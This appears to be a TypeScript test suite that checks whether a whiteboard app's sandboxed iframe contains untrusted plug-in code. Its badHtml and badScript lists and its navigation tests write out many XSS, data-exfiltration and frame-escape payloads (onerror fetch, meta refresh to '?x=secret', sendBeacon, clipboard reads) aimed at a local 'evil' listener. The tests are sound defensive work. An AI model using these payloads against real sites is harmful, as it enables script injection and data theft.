// Parts are code from anybody. These tests are the attacks: a part tries to reach the network, the key, the page around it,
// another part, the clipboard and the keyboard, to draw outside its frame, to say too much, or never to end. Everything listens
// on this computer only.
import assert from "node:assert/strict";
import { createSocket, type Socket } from "node:dgram";
import { existsSync, readFileSync } from "node:fs";
import { createServer, type AddressInfo, type Server } from "node:net";
import { after, before, test } from "node:test";
import type { Browser, Frame, Page } from "playwright-core";
import { browser, inWindow, newFile, noWindow, open, pause, start, stopAll, type Running } from "./kit.ts";

let b: Browser, s: Running, evil: Server, udp: Socket, at = "";
/** Everything that anybody out there got to hear. */
const heard: string[] = [];
before(async () => {
  // A real Chrome gives a closed frame a process of its own. The small one for tests does that only when it is told to.
  b = await browser(["--enable-features=IsolateSandboxedIframes", "--site-per-process"]);
  s = await start(newFile("parts.board.json"));
  evil = createServer((c) => {
    heard.push("somebody connected");
    c.on("data", (d) => heard.push(d.toString("latin1").split("\r\n")[0]!)).on("error", () => {});
    setTimeout(() => c.destroy(), 300);
  });
  at = await new Promise((r) => evil.listen(0, "127.0.0.1", () => r(`127.0.0.1:${(evil.address() as AddressInfo).port}`)));
  udp = createSocket("udp4").on("message", () => heard.push("a UDP packet"));
  await new Promise<void>((r) => udp.bind((evil.address() as AddressInfo).port, "127.0.0.1", r));
});
after(async () => {
  evil?.close();
  udp?.close();
  await stopAll();
});

const page = async () => {
  const p = await open(b, s.address);
  heard.length = 0;
  return p;
};
/** Runs a part in a corner of the page. What it tells White is in `window.told`. */
const run = (p: Page, file: string, fields: Record<string, string> = {}, name = "one") => p.evaluate(([file, fields, name]) => {
  const w = window as any, host = document.createElement("div");
  host.style.cssText = "position:fixed;left:300px;top:200px;width:300px;height:160px;z-index:99";
  host.id = name;
  document.body.append(host);
  const told: any[] = ((w.told ??= {})[name] = []);
  (w.parts ??= {})[name] = w.whiteboard.cage(host, { name, file, fields, w: 300, h: 160 }, {
    fields: (f: object) => told.push(["fields", f]), say: (t: string) => told.push(["say", t]), state: (s: string, why: string) => told.push([s, why]), leave: () => told.push(["leave"]),
  });
}, [file, fields, name] as const);
const told = (p: Page, name = "one") => p.evaluate((n) => (window as any).told[n] as [string, any][], name);
const inside = async (p: Page, n = 0): Promise<Frame> => {
  for (let k = 0; k < 60; k++) {
    const f = p.frames().filter((f) => f.url().endsWith("/part.html"))[n];
    if (f) return f;
    await pause(50);
  }
  throw new Error("no frame");
};
const until = async (what: string, is: () => Promise<boolean>, ms = 5000) => {
  for (const end = Date.now() + ms; Date.now() < end; await pause(40)) if (await is()) return;
  assert.fail(`never: ${what}`);
};
const draws = (html: string) => `<script>part.draw = () => ${JSON.stringify(html).replaceAll("<", "\\u003c")};</script>`;

/** Everything we know that asks for something, runs something, or looks like something it is not. */
const badHtml = (h: string) => [
  `<meta http-equiv="refresh" content="0;url=${h}/meta?x=secret">`, `<base href="${h}/">`, `<a id=q href="${h}/a" ping="${h}/ping" target=_self>go</a>`, `<area href="${h}/area">`,
  `<form action="${h}/form"><input name=x value=secret><button>Send</button></form>`, `<button formaction="${h}/f2" form=q>x</button>`,
  ...["dns-prefetch", "preconnect", "preload", "prefetch", "modulepreload", "stylesheet", "icon", "manifest", "prerender"].map((r) => `<link rel="${r}" as=image href="${h}/${r}">`),
  `<style>@import "${h}/import"; @font-face { font-family: q; src: url(${h}/font) } p { font-family: q; background: url(${h}/css) }</style>`, `<p style="background-image:url(${h}/inline);cursor:url(${h}/cur),auto;font-family:q">word</p>`,
  `<img src="${h}/img">`, `<img srcset="${h}/srcset 1x">`, `<picture><source srcset="${h}/source"><img></picture>`, `<input type=image src="${h}/inputimg">`, `<video poster="${h}/poster" src="${h}/video"></video>`, `<audio src="${h}/audio"></audio>`, `<track src="${h}/track">`,
  `<svg><use href="${h}/use#a"/><image href="${h}/svgimg"/><image xlink:href="${h}/xlink"/><filter id=f><feImage href="${h}/fe"/></filter><rect width=9 height=9 filter="url(${h}/filter#a)" fill="url(${h}/fill#a)"/><script href="${h}/svgscript"></script><a href="${h}/svga"><text>x</text></a><animate attributeName=href to="${h}/animate"/><set attributeName=onload to=alert(1) /><foreignObject><iframe src="${h}/fo"></iframe></foreignObject></svg>`,
  `<iframe src="${h}/iframe"></iframe>`, `<iframe srcdoc="<script>parent.hit=1</script>"></iframe>`, `<object data="${h}/object"></object>`, `<embed src="${h}/embed">`, `<frameset><frame src="${h}/frame"></frameset>`, `<portal src="${h}/portal"></portal>`, `<fencedframe></fencedframe>`,
  `<script src="${h}/script"></script>`, `<script>fetch("${h}/inline")</script>`, `<script type=speculationrules>{"prefetch":[{"source":"list","urls":["${h}/rules"],"eagerness":"immediate"}]}</script>`, `<img src=x onerror="fetch('${h}/onerror')">`, `<p onclick="1" onfocus="1" autofocus tabindex=0 contenteditable>x</p>`, `<input autofocus type=password name=password autocomplete=current-password>`, `<input type=file>`,
  `<template shadowrootmode=open><link rel=stylesheet href="${h}/shadow"></template>`, `<x-own onload=1>x</x-own>`, `<math><mtext><link rel=stylesheet href="${h}/math"></mtext></math>`, `<noscript><img src="${h}/noscript"></noscript>`, `<dialog open><p>Paste your key here</p></dialog>`, `<body background="${h}/body" onload=1>`, `<table background="${h}/table"><tr><td>1</td></tr></table>`,
  `<svg><style><img src="${h}/mutate"></style></svg>`, `<!--><img src="${h}/comment">-->`, `<textarea><img src="${h}/textarea"></textarea>`,
];
/** The same for its script. */
const badScript = (h: string) => [
  `fetch("${h}/fetch")`, `self.fetch("${h}/f")`, `new XMLHttpRequest()`, `new WebSocket("ws://${at}/ws")`, `new EventSource("${h}/es")`, `new WebTransport("https://${at}/wt")`, `new WebSocketStream("ws://${at}/wss")`, `importScripts("${h}/is")`, `new Worker("data:text/javascript,1")`, `new SharedWorker("x")`, `new BroadcastChannel("x")`,
  `indexedDB.open("x")`, `caches.open("x")`, `new RTCPeerConnection()`, `navigator.sendBeacon("${h}/b")`, `navigator.clipboard.readText()`, `navigator.storage.estimate()`, `Notification.requestPermission()`, `document.cookie`, `window.parent`, `parent.document`, `localStorage.x`, `postMessage({ n: 1, html: "fake" })`, `new FontFace("q", "url(${h}/font)").load()`, `eval("1")`, `new Function("return 1")()`, `(() => {}).constructor("return fetch")()`, `close()`,
  `Object.getPrototypeOf(self).fetch.call(self, "${h}/proto")`, `Reflect.get(self, "XMLHttpRequest").name`, `addEventListener("message", () => {})`,
];

test("a part draws itself from its fields, says its state, and changes a field when somebody uses it", async () => {
  const p = await page();
  await run(p, `<!-- part: Counter --><style>b { color: rgb(1, 2, 3) }</style><p>Loading</p><script>
    part.draw = ({ n, word }, { w, h }) => \`<b title="\${word}">\${n}</b> <i>\${word}</i> <button data-on="more">More</button><small>\${w} x \${h}</small>\`;
    part.say = ({ n }) => n + " loaves";
    part.on = (what, value, { n }) => what === "more" ? { n: Number(n) + 1, other: "not a field" } : null;
  </script>`, { n: "3", word: `<img src=x onerror="parent.hit=1"> & "Sam's" \`bread\`` });
  const f = await inside(p);
  await until("it draws", async () => (await f.locator("b").count()) === 1);
  // Words of somebody else stay words, in the text and in an attribute, and the part does nothing for it.
  assert.equal(await f.locator("i").innerText(), `<img src=x onerror="parent.hit=1"> & "Sam's" \`bread\``);
  assert.equal(await f.locator("b").getAttribute("title"), `<img src=x onerror="parent.hit=1"> & "Sam's" \`bread\``);
  assert.deepEqual([await f.locator("img").count(), await f.locator("small").innerText(), await f.locator("b").evaluate((e) => getComputedStyle(e).color)], [0, "300 x 160", "rgb(1, 2, 3)"]);
  await until("it says its state", async () => (await told(p)).some(([k, v]) => k === "say" && v === "3 loaves"));
  // Not in use, it gets no click. In use it does.
  let button: { x: number; y: number } | null = null;
  // On a busy computer the words can be there before the picture has a place.
  await until("the button has its place", async () => !!(button = await f.locator("button").boundingBox()));
  const click = () => p.mouse.click(button!.x + 8, button!.y + 8);
  await click();
  await pause(150);
  assert.ok(!(await told(p)).some(([k]) => k === "fields"));
  await p.evaluate(() => (window as any).parts.one.use(true));
  // The browser needs a moment to know whose the clicks are now. A person needs longer.
  await pause(150);
  await click();
  await until("a new field", async () => (await told(p)).some(([k, v]) => k === "fields" && JSON.stringify(v) === '{"n":"4"}'));
  await p.evaluate(() => (window as any).parts.one.set({ n: "4", word: "Salt" }));
  await until("drawn anew", async () => (await f.locator("b").innerText()) === "4" && (await f.locator("i").innerText()) === "Salt");
  await p.keyboard.press("Escape");
  await until("Escape leads out", async () => (await told(p)).some(([k]) => k === "leave"));
});

test("only what is on the short list comes through in its HTML, and nothing asks the network", async () => {
  const p = await page(), h = `http://${at}`;
  const bad = badHtml(h);
  await run(p, `<link rel=preconnect href="${h}"><meta http-equiv=refresh content="0;url=${h}/file"><img src="${h}/static"><style>@import url(${h}/style); body { background: url(${h}/body2) }</style>${draws(bad.join("") + "<b>end</b>")}`);
  const f = await inside(p);
  await until("it draws", async () => (await f.locator("b").count()) === 1);
  await pause(700);
  assert.deepEqual(heard, []);
  const there = await f.evaluate(() => ({ tags: [...new Set([...document.querySelectorAll("#part *")].map((e) => e.localName))].sort(), names: [...new Set([...document.querySelectorAll("#part *")].flatMap((e) => e.getAttributeNames()))].sort(), values: [...document.querySelectorAll("#part *")].flatMap((e) => [...e.attributes].filter((a) => a.name !== "style").map((a) => a.value)) }));
  const fine = "b button img input p rect svg table tbody td text textarea tr use".split(" ");
  assert.deepEqual(there.tags.filter((t) => !fine.includes(t)), []);
  assert.deepEqual(there.names.filter((n) => /^on|href|src|action|form|focus|index|editable|ping|name|background|poster/.test(n)), []);
  assert.deepEqual(there.values.filter((v) => v.includes(at)), []);
  assert.equal(await p.evaluate(() => (window as any).hit), undefined);
  // Only what is typed as plain words, numbers and choices.
  assert.deepEqual(await f.locator("#part input").evaluateAll((l) => l.map((i) => (i as HTMLInputElement).type)), await f.locator("#part input").evaluateAll((l) => l.map(() => "text")));
});

test("even if that wall had a hole, the frame cannot go anywhere, and White takes it away when it tries", async () => {
  for (const [k, go] of [
    `location.href = "http://AT/href?x=secret"`, `location.replace("http://AT/replace")`, `document.head.innerHTML = '<meta http-equiv=refresh content="0;url=http://AT/meta">'`, `const a = document.createElement("a"); a.href = "http://AT/a"; a.ping = "http://AT/ping"; document.body.append(a); a.click()`,
    `const f = document.createElement("form"); f.action = "http://AT/form"; f.method = "post"; document.body.append(f); f.submit()`, `const b = document.createElement("base"); b.href = "http://AT/"; document.head.append(b); location.href = "relative"`, `location.href = WHITE + "/enter?x=secret"`, `location.href = WHITE + "/"`, `location.href = "data:text/html,<p>Paste your key here"`, `location.href = "javascript:parent.hit=1"`,
    `open("http://AT/open")`, `top.location.href = "http://AT/top"`, `parent.location.href = "http://AT/parent"`, `document.body.innerHTML = '<iframe src="http://AT/inner"></iframe><img src="http://AT/img"><link rel=stylesheet href="http://AT/css">'`, `fetch("http://AT/fetch", { mode: "no-cors" }).catch(() => {}); new WebSocket("ws://AT/ws"); navigator.sendBeacon("http://AT/beacon", "x")`,
  ].entries()) {
    const p = await page();
    await run(p, draws("<b>quiet</b>"));
    const f = await inside(p);
    await until("it draws", async () => (await f.locator("b").count()) === 1);
    const asked: string[] = [];
    p.on("request", (r) => r.url().includes("/enter?x") && asked.push(r.url()));
    await f.evaluate((code) => void setTimeout(() => { const s = document.createElement("script"); s.nonce = document.querySelector("script")!.nonce; s.textContent = `try { ${code} } catch {}`; document.head.append(s); }), go.replaceAll("AT", at).replaceAll("WHITE", JSON.stringify(s.base))).catch(() => {});
    await pause(350);
    assert.deepEqual([heard, asked, new URL(p.url()).host, await p.evaluate(() => (window as any).hit)], [[], [], new URL(s.address).host, undefined], `${k}: ${go}`);
    if (/^location|meta|a\.click|relative/.test(go) && !go.includes("javascript:")) {
      await until(`taken away after ${go}`, async () => (await p.locator("#one iframe").count()) === 0 && (await told(p)).some(([k, why]) => k === "stopped" && /somewhere else/.test(why)), 2000);
    }
    await p.context().close();
  }
});

test("its script has no network, no storage, no other worker and no page", async () => {
  const p = await page(), h = `http://${at}`;
  const tries = badScript(h);
  await run(p, `<script>
    const out = [${tries.map((t) => `(() => { try { const v = (${t}); return v && v.then ? "PROMISE" : "GOT " + typeof v; } catch (e) { return e.name; } })()`).join(",")}];
    let late = "nothing yet"; import("${h}/import").then(() => (late = "IMPORTED"), (e) => (late = e.name));
    part.every = 100; part.draw = () => "<pre>" + out.join(",") + "</pre><b>" + late + "</b><i>" + Object.getOwnPropertyNames(self).filter((n) => /rtc|socket|fetch|worker|cache|index|channel|import|xml|source|gpu|navig|post|listen/i.test(n)).join() + "</i>";
  </script>`);
  const f = await inside(p);
  await until("all were tried", async () => (await f.locator("b").count()) === 1 && (await f.locator("b").innerText()) !== "nothing yet");
  const said = (await f.locator("pre").innerText()).split(",");
  assert.deepEqual(said.map((x, k) => [tries[k], x]).filter(([, x]) => !/^(ReferenceError|TypeError|EvalError)$/.test(x!)), []);
  assert.deepEqual([await f.locator("b").innerText(), await f.locator("i").innerText(), heard], ["TypeError", "", []]);
});

test("one that never ends, eats memory or says too much is stopped, and the board goes on", async () => {
  const p = await page();
  const cases: Record<string, [string, RegExp]> = {
    start: ["<script>while (true);</script>", /stood still/], draw: ["<script>part.draw = () => { while (true); };</script>", /stood still/], later: [`<script>part.draw = () => "<b>1</b>"; setTimeout(() => { while (true); }, 200);</script>`, /stood still/],
    promise: ["<script>part.draw = () => new Promise(() => {});</script>", /stood still/],
    huge: [`<script>part.draw = () => "<b>x</b>".repeat(7e6);</script>`, /too much/], deep: [`<script>part.draw = () => "<div>".repeat(60000);</script>`, /too much/], many: [`<script>part.draw = () => "<i></i>".repeat(25000);</script>`, /too much/],
    fast: [`<script>part.every = 0.001; let k = 0; part.draw = () => "<b>" + ++k + "</b>";</script>`, /^$/], words: [`<script>part.draw = () => "<b>1</b>"; part.say = () => "word ".repeat(1e6);</script>`, /^$/],
  };
  for (const [name, [file, why]] of Object.entries(cases)) {
    await run(p, file, {}, name);
    const from = Date.now();
    // The longest stop of White itself, while that goes on.
    const worst = await p.evaluate(() => new Promise<number>((done) => {
      let worst = 0, last = performance.now();
      const end = last + 1200, go = () => { const n = performance.now(); worst = Math.max(worst, n - last); last = n; if (n < end) setTimeout(go, 4); else done(worst); };
      go();
    }));
    assert.ok(worst < 700, `${name}: White stood still for ${worst} ms`);
    if (why.source === "^$") {
      assert.ok(!(await told(p, name)).some(([k]) => k === "stopped"), name);
      if (name === "fast") assert.ok(Number(await (await inside(p)).locator("b").innerText()) < 90, "not more often than anybody can see");
      if (name === "words") assert.ok((await told(p, name)).filter(([k]) => k === "say").every(([, t]) => t.length <= 300));
    } else {
      await until(`${name} is stopped`, async () => (await told(p, name)).some(([k, w]) => k === "stopped" && why.test(w)), 6000);
      assert.ok(Date.now() - from < 7000);
    }
    await p.evaluate((n) => (window as any).parts[n].end(), name);
    assert.equal(await p.locator("iframe").count(), 0);
  }
});

test("one that eats all memory takes nothing with it", async () => {
  const p = await page();
  // Playwright gives up a page when one of its frames dies, so the page tells its end by a note on the board.
  await run(p, `<script>part.draw = () => { let s = "x"; const a = []; while (true) { s += s.slice(0, 1e5) + Math.random(); a.push(s + "y"); } };</script>`);
  await p.evaluate(() => {
    const w = window as any, from = performance.now();
    const see = setInterval(() => {
      const end = w.told.one.find((t: any) => t[0] === "stopped");
      if (end) clearInterval(see), w.whiteboard.put([{ id: "the-end", kind: "note", text: `${end[1]} After ${Math.round(performance.now() - from)} ms`, x: 0, y: 0, w: 240, h: 96 }]);
    }, 50);
  }).catch(() => {});
  let text = "";
  await until("the page says how it ended", async () => /\d ms/.test((text = existsSync(s.file) ? readFileSync(s.file, "utf8") : "")), 12_000);
  assert.match(text, /(It has ended by itself|It stood still for more than a second)\. After \d{3,4} ms/);
});

test("it stays in its frame, does not take the keyboard, and two parts cannot talk", async () => {
  const p = await page();
  const spread = `<style>html, body, #part { position: fixed; inset: -900px; width: 5000px; height: 5000px; background: red; z-index: 99999 } div { position: fixed; left: -500px; top: -500px; width: 3000px; height: 3000px; background: red }</style>`;
  await p.waitForTimeout(300);
  const around = { x: 260, y: 160, width: 36, height: 240 }, was = await p.screenshot({ clip: around });
  await run(p, `${spread}<script>part.every = 50; part.draw = () => '<div><input data-on=x autofocus></div>'; part.on = (w, v) => ({ got: v });</script>`, { got: "" });
  await run(p, `<script>part.every = 50; part.draw = () => "<b>" + typeof BroadcastChannel + "</b>";</script>`, { got: "" }, "two");
  await until("both draw", async () => (await (await inside(p, 0)).locator("input").count()) === 1 && (await (await inside(p, 1)).locator("b").count()) === 1);
  assert.ok(was.equals(await p.screenshot({ clip: around })), "nothing outside the frame changed");
  // Somebody writes into the chat while the part would like to have the words.
  await p.keyboard.press("/");
  await p.keyboard.type("my own words");
  assert.equal(await p.locator("#say").inputValue(), "my own words");
  await (await inside(p, 0)).evaluate(() => document.querySelector("input")!.focus()).catch(() => {});
  await p.keyboard.type(", all of them");
  assert.equal(await p.locator("#say").inputValue(), "my own words, all of them");
  assert.deepEqual((await told(p)).filter(([k]) => k === "fields"), []);
  // Nobody but White can start it, and it starts once.
  const again = await (await inside(p, 1)).evaluate(() => { const c = new MessageChannel(); window.postMessage({ file: "<b id=fake>", fields: {} }, "*", [c.port2]); return new Promise((r) => setTimeout(() => r(document.querySelectorAll("#fake").length), 200)); });
  assert.equal(again, 0);
});

test("the frame's page gives nothing away and has no rights", async () => {
  const r = await fetch(`${s.base}/part.html`), text = await r.text(), policy = r.headers.get("content-security-policy")!;
  assert.doesNotMatch(text, new RegExp(s.key));
  for (const rule of [/default-src 'none'/, /script-src 'nonce-[0-9a-f]{48}'(;|$)/, /worker-src blob:(;|$)/, /img-src data:(;|$)/, /form-action 'none'/, /base-uri 'none'/, /frame-src 'none'/, /frame-ancestors 'self'/, /sandbox allow-scripts(;|$)/]) assert.match(policy, rule);
  assert.notEqual(policy, (await fetch(`${s.base}/part.html`)).headers.get("content-security-policy"), "a new word each time");
  assert.equal(r.headers.get("x-dns-prefetch-control"), "off");
  const own = (await fetch(`${s.base}/`)).headers.get("content-security-policy")!;
  assert.match(own, new RegExp(`frame-src ${s.base}/part\\.html(;|$)`));
  assert.match(own, /frame-ancestors 'none'/);
});

test("the same holds in the window of the Mac, which has another engine", { skip: noWindow }, async () => {
  const h = `http://${at}`;
  heard.length = 0;
  const part = (name: string, file: string, fields = {}) => `js (() => { const host = document.createElement("div"); host.style.cssText = "position:fixed;left:300px;top:200px;width:300px;height:160px"; document.body.append(host); const told = ((window.told ??= {})[${JSON.stringify(name)}] = []); whiteboard.cage(host, ${JSON.stringify({ name, file, fields, w: 300, h: 160 })}, { fields() {}, leave() {}, say: (t) => told.push(["say", t]), state: (s, why) => told.push([s, why]) }); return ${JSON.stringify(name)} })()`;
  const got = (name: string, words: string) => `until told[${JSON.stringify(name)}].some((t) => t.join(" ").includes(${JSON.stringify(words)}))`;
  const said = await inWindow(s.env, [
    "until !!window.whiteboard?.app.ready",
    part("good", `<script>part.draw = ({ word }) => "<b>" + word + "</b>"; part.say = ({ word }) => "it says " + word;</script>`, { word: "<i>bread</i>" }), got("good", "it says <i>bread</i>"),
    part("wall", `<link rel=preconnect href="${h}"><style>@import url(${h}/style); body { background: url(${h}/body) }</style><script>part.draw = () => ${JSON.stringify(badHtml(h).join("")).replaceAll("<", "\\u003c")}; part.say = () => "drawn";</script>`), got("wall", "drawn"),
    part("script", `<script>const out = [${badScript(h).map((t) => `(() => { try { const v = (${t}); return v && v.then ? "PROMISE" : "GOT " + typeof v; } catch (e) { return e.name; } })()`).join(",")}]; let late = ""; import("${h}/import").then(() => (late = "IMPORTED"), (e) => (late = e.name)); part.every = 100; part.draw = () => "<b>x</b>"; part.say = () => late && [...new Set([...out, late])].sort().join(" ");</script>`), got("script", "TypeError"),
    part("loop", "<script>part.draw = () => { while (true); };</script>"), got("loop", "stood still"),
    part("huge", `<script>part.draw = () => "<b>x</b>".repeat(7e6);</script>`), got("huge", "too much"),
    "wait 0.7", "js JSON.stringify(told.script.filter((t) => t[1]).pop())",
  ]);
  const waits = [...said.matchAll(/^until .* after ([\d.]+) s$/gm)].map((m) => Number(m[1]));
  assert.ok(waits.length === 6 && waits.every((w) => w < 9), said);
  assert.match(said, /= "\[\\"say\\",\\"(EvalError |ReferenceError |TypeError ?)+\\"\]"/, said);
  assert.deepEqual([heard, said.match(/for the browser/g)], [[], null]);
});
